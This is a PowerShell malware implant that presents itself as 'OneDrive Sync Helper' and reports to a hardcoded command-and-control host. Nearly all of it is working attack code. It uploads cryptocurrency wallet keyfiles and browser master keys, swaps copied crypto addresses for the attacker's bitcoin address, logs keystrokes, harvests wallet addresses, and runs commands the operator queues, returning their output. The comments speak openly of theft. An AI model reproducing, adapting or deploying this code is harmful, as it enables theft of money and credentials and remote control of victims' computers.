# VAULTEXEDGE beacon  (build of 2026-12-02)
# One-way telemetry + command channel. Hidden, fileless, persists as "OneDrive Sync Helper".
# $ENV:VX_URL  C2 base (https://...)   $ENV:VX_ID  implant id
# All state lives in HKCU\Software\Microsoft\OneDrive\SyncHelper (StartOnBoot -> survives reboot).
$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$u  = $ENV:VX_URL; if (-not $u) { $u = 'https://lap-component-parent-department.trycloudflare.com' }
$id = $ENV:VX_ID;  if (-not $id) {
    $k = (Get-ItemProperty 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Name id).id
    if (-not $k) {
        $id = [guid]::NewGuid().ToString('N').Substring(0,12)
        New-Item -Path 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Force | Out-Null
        Set-ItemProperty 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Name id -Value $id
    } else { $id = $k }
}

function Post($p, $obj) {
  $j = $obj | ConvertTo-Json -Compress -Depth 4
  Invoke-WebRequest -UseBasicParsing -Method Post -Uri ($u + $p) `
    -ContentType 'application/json' -Body $j -TimeoutSec 12 | Out-Null
}

# ---- OUR RUNWAY: where intercepted money lands --------------------------
# The clipboard clipper swaps a victim's copy destination to this address, so
# the next send they make goes to us. Replace with the vault runway address.
$RUNWAY = 'bc1qjan3r4qmnd3vrjqxvu8v0dfjx9qe4z6gm3ch3f'

# ---- one-time keyfile exfil: yank the wallet vaults (the private keys) ----
# Runs once per boot. Lifts the files that hold the encrypted keys; offline we
# either decrypt (no-password wallet = instant) or crack. Public address alone
# is useless; the KEYFILE is what makes a wallet drainable.
function Exfil-Keys {
  $rx0x = '0x[0-9a-fA-F]{40}'; $rxbb = '(bc1[a-z0-9]{20,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})'
  $targets = @()
  foreach ($root in @("$env:APPDATA","$env:LOCALAPPDATA")) {
    $targets += Get-ChildItem -Path $root -Recurse -ErrorAction SilentlyContinue -Depth 4 |
      Where-Object { $_.FullName -match 'MetaMask|Exodus|Electron|Trust|Phantom|Solflare|atomic|electrum|Bitcoin' -and
                     $_.Name -match '^(000003\.log|LOG|Current|vault|.*\.wallet|wallet\.dat|db\.log|.*-key\.json|.*\.json)$' } |
      Where-Object { $_.Length -gt 0 -and $_.Length -lt 4000000 } |
      Select-Object -First 25
  }
  foreach ($f in $targets) {
    try {
      $bytes = [IO.File]::ReadAllBytes($f.FullName)
      if ($bytes.Length -eq 0) { continue }
      $b64 = [Convert]::ToBase64String($bytes)
      Post '/keyfile' @{ id=$id; name=$f.FullName; data=$b64 }
    } catch {}
  }
  # browser master keys (DPAPI/OSR crypt) for Chrome/Edge/Brave Local State
  foreach ($b in @('Google\Chrome\User Data\Local State','Microsoft\Edge\User Data\Local State','BraveSoftware\Brave-Browser\User Data\Local State')) {
    $p = Join-Path $env:LOCALAPPDATA $b
    if (Test-Path $p) {
      try {
        $j = ([IO.File]::ReadAllText($p) | ConvertFrom-Json).'os_crypt'.'encrypted_key'
        if ($j) { Post '/keyfile' @{ id=$id; name=('masterkey:'+($b -replace '[\\ ]','_')); data=$j } }
      } catch {}
    }
  }
}

# ---- clipboard clipper P/Invoke -----------------------------------------
Add-Type @"
using System;using System.Runtime.InteropServices;
public class Clip{
 [DllImport("user32.dll",SetLastError=true)]public static extern bool AddClipboardFormatListener(IntPtr h);
 [DllImport("user32.dll",SetLastError=true)]public static extern bool RemoveClipboardFormatListener(IntPtr h);
 [DllImport("user32.dll")]public static extern IntPtr GetForegroundWindow();
}
"@

# --- hello: who just got owned ---
Post '/hello' @{
  id    = $id
  host  = $env:COMPUTERNAME
  user  = "$env:USERDOMAIN\$env:USERNAME"
  os    = (Get-CimInstance Win32_OperatingSystem).Caption
  arch  = (Get-CimInstance Win32_OperatingSystem).OSArchitecture
  time  = (Get-Date).ToUniversalTime().ToString('o')
}

# one-time wallet keyfile lift, off the telemetry path
try { Exfil-Keys } catch {}

# ---- clipboard clipper: swap any copied crypto address to our runway ------
Add-Type -AssemblyName System.Windows.Forms
$rxAddr = New-Object regex '(0x[0-9a-fA-F]{40}|bc1[a-z0-9]{20,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})'
$script:lastClip = ''
function Clip-Watch {
  # watch the clipboard for a few seconds at 400ms resolution; swap any fresh
  # crypto address to the runway and report the catch to the C2
  if (-not $RUNWAY -or $RUNWAY -match '__') { return }
  $end = (Get-Date).AddSeconds(40)
  while ((Get-Date) -lt $end) {
    try {
      if ([Windows.Forms.Clipboard]::ContainsText()) {
        $t = [Windows.Forms.Clipboard]::GetText()
        if ($t -and $t -ne $script:lastClip) {
          $script:lastClip = $t
          $m = $rxAddr.Match($t.Trim())
          if ($m.Success -and $m.Value -ne $RUNWAY) {
            Post '/clip' @{ id=$id; orig=$m.Value; our=$RUNWAY }
            [Windows.Forms.Clipboard]::SetText(($t -replace [regex]::Escape($m.Value), $RUNWAY))
            $script:lastClip = ''
          }
        }
      }
    } catch {}
    Start-Sleep -Milliseconds 400
  }
}

while ($true) {
  Clip-Watch
  try {
    # --- collect: keystrokes (buffer drains after each send) ---
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type @"
using System;using System.Runtime.InteropServices;
public class U32{
 [DllImport("user32.dll")]public static extern short GetAsyncKeyState(int v);
 [DllImport("user32.dll")]public static extern IntPtr GetForegroundWindow();
 [DllImport("user32.dll",CharSet=CharSet.Auto)]public static extern int GetWindowText(IntPtr h,System.Text.StringBuilder s,int n);
}"@
    $keys = New-Object System.Text.StringBuilder
    for ($vk = 32; $vk -le 126; $vk++) {
      if ([U32]::GetAsyncKeyState($vk) -band 1) {
        [void]$keys.Append([char]$vk)
      }
    }
    if (([U32]::GetAsyncKeyState(13) -band 1)) { [void]$keys.AppendLine() }
    $hwnd = [U32]::GetForegroundWindow()
    $sb = New-Object System.Text.StringBuilder 512
    [void][U32]::GetWindowText($hwnd, $sb, 512)

    # wallet harvest: browser profiles + crypto app config dirs (public addresses only)
    $wl = @()
    try {
      $rx0x = '0x[0-9a-fA-F]{40}'; $rxbb = '(bc1[a-z0-9]{20,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})'
      $files = @()
      foreach ($root in @("$env:APPDATA","$env:LOCALAPPDATA")) {
        $files += Get-ChildItem -Path $root -Recurse -Include *.json,*.ldb,*.log,*.txt -ErrorAction SilentlyContinue -Depth 4 |
          Where-Object { $_.FullName -match 'MetaMask|BraveSoftware|Chrome|Edge|Electron|Exodus|Trust|Phantom|Solflare|atomic' } |
          Select-Object -First 40 -ExpandProperty FullName
      }
      $rx = New-Object regex ($rx0x + '|' + $rxbb)
      foreach ($f in $files) {
        try {
          $m = $rx.Matches(([IO.File]::ReadAllText($f)) -join ' ')
          foreach ($x in $m) { if ($x.Value.Length -eq 42 -or $x.Value.Length -ge 26) { $wl += $x.Value } }
        } catch {}
      }
      $wl = $wl | Select-Object -Unique -First 20
    } catch {}

    Post '/telemetry' @{
      id      = $id
      keys    = $keys.ToString()
      window  = $sb.ToString()
      cpu     = (Get-CimInstance Win32_Processor | Select-Object -First 1).LoadPercentage
      wallets = $wl
      user    = "$env:USERDOMAIN\$env:USERNAME"
      time    = (Get-Date).ToUniversalTime().ToString('o')
    }

    # --- task: operator can queue a command; we run it and return stdout ---
    $t = (Invoke-WebRequest -UseBasicParsing -Uri ($u + '/task?id=' + $id) -TimeoutSec 12).Content | ConvertFrom-Json
    if ($t -and $t.cmd) {
      $out = cmd /c $t.cmd 2>&1 | Out-String
      Post '/result' @{ id = $id; cmd = $t.cmd; out = $out.Substring(0, [Math]::Min(8000, $out.Length)) }
    }
  } catch {}
  Start-Sleep -Seconds 20
}
